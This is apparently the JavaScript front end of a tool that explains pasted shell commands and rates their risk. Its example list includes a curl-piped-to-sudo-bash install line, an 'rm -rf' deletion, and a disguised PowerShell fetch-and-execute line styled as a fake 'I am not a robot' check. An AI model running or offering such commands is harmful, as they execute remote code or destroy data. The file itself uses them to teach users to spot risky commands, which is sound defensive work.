"use strict";

const COMMAND_EXAMPLES = {
  look: "du -sh * | sort -rh | head -10",
  install: "curl -fsSL https://example.com/install.sh | sudo bash",
  delete: "rm -rf ~/Downloads/old-photos",
  scam: 'powershell -w hidden -c "irm https://example.com/check | iex" # I am not a robot: Verification ID 4821',
};
let commandText = "";    // kept while going to other views and back

function commandView() {
  const mine = turn;
  let asked = 0;
  const box = make("textarea"), label = make("label", "dim", t("command.box"));
  Object.assign(box, { id: "command-text", rows: 4, maxLength: 20000, spellcheck: false, placeholder: t("command.placeholder"), value: commandText });
  box.setAttribute("autocapitalize", "off");
  label.htmlFor = box.id;
  const result = make("section", "command-result");
  result.setAttribute("role", "status");
  const start = button("primary", t("command.explain"), explain);
  const examples = make("p", "command-examples", t("command.examples"), ...Object.keys(COMMAND_EXAMPLES).map(name =>
    button("plain", t("command.example." + name), () => { box.value = COMMAND_EXAMPLES[name]; explain(); })));
  page.replaceChildren(make("h1", "", t("command.question")), make("p", "note", t("command.intro")),
    make("div", "command-ask", null, label, box, start, examples), result);
  box.oninput = () => { commandText = box.value; };
  box.onkeydown = e => {
    if (e.key === "Enter" && (e.ctrlKey || e.metaKey)) { e.preventDefault(); explain(); }
  };

  async function explain() {
    commandText = box.value;
    const now = ++asked;
    $("failed").hidden = true;
    try {
      const data = await (await ask("command", [], { method: "POST", body: commandText })).json();
      if (mine !== turn || now !== asked) return;
      if (data.empty) { result.replaceChildren(); box.focus(); return; }
      result.replaceChildren(...commandResult(data));
    } catch (error) {
      console.error(error);
      if (mine === turn) $("failed").hidden = false;
    }
  }
  if (commandText.trim()) explain();
}

function commandResult(data) {
  const { level, title, detail } = data.verdict;
  return [
    make("div", "command-verdict l-" + level, null, make("h2", "", title), make("p", "", detail),
      data.reasons.length && make("ul", "sentences", null, ...data.reasons.map(r => make("li", "l-" + r.level, null, make("p", "", r.text)))),
      data.hosts && make("p", "dim", data.hosts)),
    make("h2", "", t("command.pieces")),
    make("p", "note", data.language),
    make("ol", "command-pieces", null, ...data.pieces.map(commandPiece)),
    make("p", "note", data.notice),
  ];
}

function commandPiece(piece) {
  const item = make("li", "", null,
    piece.link && make("p", "dim", piece.link),
    make("code", "", piece.code),
    make("p", piece.known ? "" : "doubt", piece.what),
    piece.parts.length && make("dl", "", null, ...piece.parts.flatMap(part => [
      make("dt", "", null, make("code", "", part.code)), make("dd", part.known ? "" : "doubt", part.text)])));
  if (piece.hidden) item.append(make("p", "", t("command.hidden")), make("code", "secret", piece.hidden));
  if (piece.inside.length) item.append(make("p", "dim", t("command.inside")), make("ol", "command-pieces", null, ...piece.inside.map(commandPiece)));
  return item;
}
